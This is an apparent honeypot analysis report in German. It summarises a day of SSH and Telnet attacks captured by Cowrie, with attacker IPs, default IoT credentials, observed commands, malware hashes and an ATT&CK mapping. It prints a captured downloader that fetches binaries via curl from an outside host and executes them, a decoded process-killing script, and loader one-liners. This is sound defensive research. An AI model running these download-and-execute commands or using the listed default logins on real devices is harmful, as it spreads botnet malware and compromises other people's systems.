# Ergebnisse nach rund 25 Stunden

**Zeitraum:** 08.12.2026, 22:30 UTC bis 09.12.2026, 23:33 UTC
**Quelle:** `scripts/report.sh` (eigene Tests von 127.0.0.1 herausgefiltert)

---

## Übersicht

| Kennzahl | Wert |
|---|---|
| Verbindungen total | **6'407** |
| Eindeutige IP-Adressen | **144** |
| davon SSH | 5'370 |
| davon Telnet | 1'037 |
| Erfolgreiche Logins* | 6'008 |
| Fehlgeschlagene Logins | 19 |

\* Cowrie lässt absichtlich fast jedes Passwort zu, damit die Angreifer weitermachen und man ihr Verhalten sieht.

---

## Angreifer

| Verbindungen | IP / Netz | Beobachtung |
|---|---|---|
| ~5'100 | `77.239.124.0/24` (4 IPs: .147, .155, .216, .235) | Ein Betreiber verteilt die Last auf mehrere Adressen und führt fast nur `uname` aus. Reine **Aufklärung**. |
| 660 | `103.153.68.126` | Greift an **und** hostet die Malware selbst |
| ≤ 62 | diverse | Einzelne Scanner und vermutlich bereits infizierte Geräte |

Mehrere IPs (z. B. `92.177.186.179`, `68.172.224.74`) laden ihre Malware ebenfalls von `103.153.68.126`. Das sind sehr wahrscheinlich **schon infizierte Geräte, die sich selbst weiterverbreiten**. Man sieht hier, wie ein Botnetz wächst.

---

## Benutzer / Passwort

| Anzahl | Kombination | Bemerkung |
|---|---|---|
| 252 | `ftp` / `ftp` | |
| 207 | `admin` / `firetide` | Standard-Login bestimmter Netzwerkgeräte |
| 107 | `default` / `tluafed` | «default» rückwärts, bekannter IoT-Standard-Login |
| 90 | `admin` / `admin` | |
| 31 | `admin` / `0000` | |

Die Bots arbeiten offensichtlich mit **Listen von Hersteller-Passwörtern** und nicht mit Zufallspasswörtern.

---

## Befehle und ihr Zweck

| Anzahl | Befehl (gekürzt) | Bedeutung |
|---|---|---|
| 5'174 | `uname -s -v -n -r -m` | System und **CPU-Architektur** ermitteln, um die passende Malware zu wählen |
| 2'445 | `for pid in /proc/[0-9]*; … kill -9` | **Konkurrenz-Killer**: tötet Prozesse ohne normale System-Bibliotheken (typisch für fremde Malware) |
| 2'441 | `while read line … /proc/mounts … kill -9` | tötet vermutlich Prozesse, die sich über Mount-Tricks in `/proc` verstecken |
| 739 / 720 | `busybox echo -ne "\x00…" >> .d; chmod 777 .d; ./.d` | **Echo-Loader**: schreibt ein Programm Byte für Byte, wenn kein `wget`/`curl` vorhanden ist |
| ~460 je | `> /tmp/0 && chmod 777 /tmp/0 && /tmp/0` | testet, wo Dateien **geschrieben und ausgeführt** werden dürfen |
| 6 | `/bin/busybox HISILICON` | prüft auf HiSilicon-Chips (verbreitet in IP-Kameras und DVRs) |

---

## Gefangene Malware

| SHA-256 | Typ | Inhalt |
|---|---|---|
| `f533f666179c215da97d8154ecb73df394eccc2a8edbb21b6f14d31b4fc75d77` | Shell-Skript | **Downloader** für `arm5`, `arm7`, `mips`, `mipsel` |
| `ed1289d0a025e03657f3f19a8750aac536232d067cf8860fb6723ab88373562c` | Shell-Skript (Echo-Loader) | **Mirai-Killer**, sucht Prozesse mit `dvrHelper` und tötet sie |
| `7cd387f747fd80ccd90b9a73b3d4eb21f6d96f9395129fd3af8701712881d642` | Shell-Skript | Prozess-Killer über `/proc/*/exe` (nur teilweise übertragen) |
| `5719bf7113fb6d32a1d54a8b2acb325775e1b775acd7d122a4022bd71ce61394` | Shell-Skript | noch nicht analysiert |

### Downloader (`f533…`)

```sh
rm -rf PLXMKJ WQZRTY …                                   # alte Versionen entfernen
curl http://103.153.68.126/arm5 -o WQZRTY; chmod 777 WQZRTY; ./WQZRTY telnet
curl http://103.153.68.126/arm7 -o YUIOXC; chmod 777 YUIOXC; ./YUIOXC telnet
curl http://103.153.68.126/mips -o GHJKLB; chmod 777 GHJKLB; ./GHJKLB telnet
curl http://103.153.68.126/mipsel -o MNCXOP; chmod 777 MNCXOP; ./MNCXOP telnet
```

- Alle Architekturen werden nacheinander probiert. Die falschen stürzen ab, die passende läuft.
- Zufällige Dateinamen erschweren die Erkennung.
- Das Argument `telnet` ist vermutlich eine Markierung des Infektionswegs (nicht bestätigt).

**VirusTotal:** Die Sandbox *Zenbox Linux* stuft die Datei als `MALWARE TROJAN EVADER` ein. Verhaltens-Tags: `self-delete`, `detect-debug-environment`, `sets-process-name`, `service-scan`. Die Datei ist auch in VirusTotal-Sammlungen anderer Honeypots enthalten.

### Mirai-Killer (`ed1289…`)

Per `busybox echo -ne` hex-kodiert in die Datei `.ntpf` geschrieben. Dekodiert:

```sh
for proc_dir in /proc/*; do
  pid=${proc_dir##*/}
  # Skip non-numeric directories
  …
  # Get the command line of the process
  cmdline=$(tr '\0' ' ' < /proc/$pid/cmdline 2> /dev/null)
  # Check if the command line contains "dvrHelper"
  if echo "$cmdline" | grep -q "dvrHelper"; then
      kill -9 …
```

`dvrHelper` ist ein bekannter Name aus dem **Mirai**-Botnetz. Der Angreifer entfernt also gezielt die Konkurrenz, um das Gerät für sich allein zu haben: ein **Botnetz-Krieg** um dieselben IoT-Geräte.

> «Clean» bei VirusTotal heisst nicht «harmlos»: Kurze Downloader-Skripte haben oft keine Signatur. Gefährlich sind die nachgeladenen Programme.

---

## Zuordnung zu MITRE ATT&CK

| Technik | ID | Beobachtet als |
|---|---|---|
| Brute Force: Password Guessing | T1110.001 | tausende Login-Versuche |
| Valid Accounts: Default Accounts | T1078.001 | `admin/firetide`, `default/tluafed` |
| System Information Discovery | T1082 | `uname -s -v -n -r -m` |
| Process Discovery | T1057 | Schleifen über `/proc/*` |
| Command and Scripting Interpreter: Unix Shell | T1059.004 | Shell-Skripte und Einzeiler |
| Ingress Tool Transfer | T1105 | `curl`/`wget` von `103.153.68.126` |
| File and Directory Permissions Modification | T1222 | `chmod 777` |
| Indicator Removal: File Deletion | T1070.004 | `rm -rf`, `self-delete` |

Das Töten fremder Malware-Prozesse habe ich keiner ATT&CK-Technik eindeutig zugeordnet. Aus Sicht des Angreifers ist es «Konkurrenz entfernen», keine Technik gegen den Verteidiger.
